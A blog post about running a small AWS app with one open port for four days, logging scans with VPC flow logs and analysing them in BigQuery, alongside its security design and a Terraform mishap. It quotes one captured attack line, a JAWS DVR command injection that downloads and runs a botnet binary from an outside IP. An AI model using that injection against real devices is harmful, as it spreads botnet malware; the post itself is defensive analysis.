---
title: "Who's Knocking? I Left a Door Open on AWS for Four Days and Watched the Internet Walk Up to It"
date: 2026-12-14
tags: ["AWS", "Terraform", "VPC Flow Logs", "Security Groups", "BigQuery", "Honeypot", "Cloud Security"]
description: "A small 3-tier app on AWS, built in Terraform with one public port, logged every connection for four days. The first bot arrived in 80 minutes. 12,964 IPs later, nobody got in, and BigQuery told me exactly who tried."
featured: true
summary: "I built a small 3-tier app on AWS in Terraform, left one port open to the internet for four days, then pulled every log across clouds into Google BigQuery to see who came knocking. The first bot showed up in 80 minutes. Nobody got in."
cover: "/images/whos-knocking/architecture.webp"
coverAlt: "Who's Knocking architecture: an nginx frontend in a public subnet, an API and RDS Postgres in a private subnet, VPC flow logs to S3 and CloudWatch, and BigQuery in Google Cloud pulling the logs."
repo: "https://github.com/Princessx0x0/whos-knocking"
stats:
  - { value: "80 min", label: "Until the first bot" }
  - { value: "12,964", label: "Unique IPs that knocked" }
  - { value: "89%", label: "Stopped at the security group" }
  - { value: "0", label: "Got through" }
---

I wanted to know what actually happens to a server the moment it gets a public IP. Not the textbook answer, the real one. So I built a deliberately tiny guestbook app on AWS, built it the way a real one should be built, left its front door open for four days, and analysed every knock in Google BigQuery.

Within 80 minutes, the first bot arrived. By the end, **12,964 different IP addresses** had tried to get in. **89% were stopped at the door.** Nobody got through.

The code, Terraform and SQL are all [on GitHub](https://github.com/Princessx0x0/whos-knocking). This post is the story.

[![Who's Knocking architecture (click to open full size)](/images/whos-knocking/architecture.webp)](/images/whos-knocking/architecture.webp)

## What I built

Three tiers, one public IP:

- **Frontend (public subnet):** nginx on a `t4g.micro`. The only public IP in the whole build. It serves the page and passes `/api/` requests inward. It is also the honeypot.
- **API (private subnet):** a small Python service. No public IP and no route to the internet.
- **Database (private subnet):** RDS Postgres 17, encrypted. It can answer queries but can never start a connection.
- **Logging:** VPC Flow Logs record every connection attempt, accepted or rejected, to S3 as Parquet. nginx logs capture what each visitor actually asked for.
- **Alerting:** rejected traffic is copied to CloudWatch, and an alarm emails me when more than 200 connections are rejected in five minutes.
- **Analysis:** BigQuery pulls both log sources from S3 across clouds, and seven SQL views turn 138,290 raw records into answers.

Everything is Terraform: 50 resources, all destroyed at the end.

## The security decisions that mattered

**One door: port 80.** The frontend's security group allows HTTP from anyone and nothing else from the internet. 84,344 attempts on every other port (SSH, Telnet, RDP, HTTPS) were silently dropped.

![Frontend security group inbound rules](/images/whos-knocking/sg-frontend-inbound.webp)

**No NAT gateway.** The API only needed two Amazon Linux packages, and AWS hosts those repos in S3. So instead of a NAT gateway, which would open a path to the entire internet and cost around $30 a month just to exist, the private subnet gets a free **S3 gateway endpoint**. It is not a box, it is a route: "traffic for S3 goes down this corridor". If you know GCP, it is the same idea as Private Google Access. `curl google.com` from the API times out; `dnf install postgresql16` works. A side effect I liked: the API could not install anything from PyPI, so I wrote it with Python's standard library. Less supply-chain risk, and a compromised server cannot download tools.

**SSH with no public IP, no bastion and no SSH keys.** I reach the servers through an **EC2 Instance Connect Endpoint**. AWS checks who I am (my login, with MFA), and the endpoint, which sits inside the private subnet, opens the SSH connection for me. From the street, port 22 is just a wall. That is the wall the 940 SSH attempts hit.

**Rules point at security groups, not IPs.** "8080 from `wk-frontend`" survives a server being replaced. An IP address does not, and mine changed (more on that below).

**The database can answer, but never call out.** `wk-db` has no outbound rules at all. Security groups are stateful, so replies to the API still flow. What the database cannot do is start a conversation, so even a compromised database could not phone home.

**Least privilege at every layer.** The app's database user can `SELECT` and `INSERT`, and `DELETE` returns *permission denied* (I tested it). The API runs under systemd sandboxing. The frontend's IAM role can upload to `nginx/*` and nothing else. BigQuery's AWS key could read one bucket, was created outside Terraform so it never landed in state, and was deleted the day the transfer finished.

**IMDSv2 required.** A typical SSRF bug can only make an app send a simple GET. IMDSv2 needs a PUT first to get a session token, so the SSRF cannot reach the server's IAM credentials. That gap is how the Capital One breach happened in 2019.

## What the bots did

The top doors they tried, straight from the flow logs:

| Port | What it is | Attempts | Unique IPs |
|---|---|---|---|
| 0 | ICMP ping ("anyone home?") | 1,395 | 564 |
| 443 | HTTPS (never opened) | 748 | 493 |
| 22 | SSH | 711 | 359 |
| 23 | Telnet (IoT botnets) | 700 | 373 |
| 3389 | RDP | 404 | 211 |
| 34567 | DVR / CCTV recorders | 238 | **26** |

Port 34567 stood out: 238 attempts from only 26 IPs. A small group of very persistent attackers is a botnet signature.

The nginx logs showed what they asked for. Every request got a 400 or 404, because there was nothing there to find: `/.env` and `/.git/config` from people hunting for leaked secrets, Jenkins and Spring Boot admin panels, guessed backup files like `db.zip`, router login pages from the same IP every twenty minutes like clockwork, Cisco and Fortinet VPN portals, and a Mozi botnet command injection.

### One campaign, caught by two sensors

nginx caught this:

```
/shell?cd /tmp; rm -rf *; wget 102.220.163[.]30/jaws; sh /tmp/jaws
```

It is a command injection against the JAWS web server built into cheap DVR and CCTV recorders. If it had worked, it would have wiped `/tmp`, downloaded a botnet binary and run it. At the same time, the flow logs showed that persistent knocking on port 34567, the DVR port. Two independent sensors, one campaign: someone was hunting CCTV recorders.

I also learned that polite scanners (Censys, Palo Alto Cortex Xpanse) map the whole internet, and attackers use the same kind of maps. Censys even fingerprinted my server as nginx from the default 404 page's logo, despite `server_tokens off`. Hide the version *and* replace the error pages.

## The one alert: 85 ports in 28 seconds

Normal background noise sat at 40 to 100 rejects per five minutes. In four days, the alarm fired **once**.

![CloudWatch alarm graph](/images/whos-knocking/cloudwatch-alarm.webp)

I took the window to BigQuery:

```sql
SELECT source_ip, COUNT(*) AS flows, COUNT(DISTINCT dstport) AS ports_tried,
       MIN(seen_at) AS first_seen, MAX(seen_at) AS last_seen
FROM whos_knocking.v_external_flows
WHERE action = 'REJECT'
  AND seen_at BETWEEN '2026-12-11 04:30:00' AND '2026-12-11 05:00:00'
GROUP BY source_ip ORDER BY flows DESC LIMIT 10;
```

One IP tried **85 different ports in 28 seconds**: a classic vertical port scan. The alarm and the data agreed. One real alert, zero false alarms.

![BigQuery investigation of the alert](/images/whos-knocking/bigquery-alert-triage.webp)

## What broke

The big one: on day four, a small monitoring change **silently replaced both servers**. My AMI lookup used `most_recent = true`, AWS had published a newer Amazon Linux image, and changing a server's image forces Terraform to destroy and recreate it.

The frontend lost three days of nginx logs and its public IP changed. At 1am I thought I had been hacked because the site timed out. It was just the old address. The API lost everything I had installed by hand, so the guestbook returned **502 for three days**, and nobody noticed, because my monitoring watched for attacks, not health. EC2 reported "3/3 checks passed" the entire time, because it checks the machine, not the app.

![EC2 instances reporting healthy while the app was down](/images/whos-knocking/instances.webp)

The database and flow logs were untouched, so nothing was lost where it mattered. I caught it the next day when a plan said "2 to destroy" and I expected zero.

What I changed: read every plan for `destroy` before typing yes; `ignore_changes = [ami]` or pin the AMI; put server setup in code, never by hand; ship logs off the box from day one; alarm on health, not just on attacks.

## What I took away

- The internet finds you in minutes, not days, and most of it is automated, patient and boring. That is exactly why defaults matter.
- Arrows in a security diagram show who *starts* the conversation. Stateful security groups only need the first direction.
- Silent drops look different from closed ports. Security groups do not reply, so scanners see "filtered", not "closed".
- Breaking things is the best teacher. Every mistake above is something I will check first next time.

The whole thing cost about £3 on a real AWS account, mostly because there was no NAT gateway and I ran `terraform destroy` as soon as I was done.

Next I want HTTPS with a real certificate, custom error pages, a health-check alarm, and `terraform plan` on every pull request, so "2 to destroy" gets caught in review instead of at 1am.
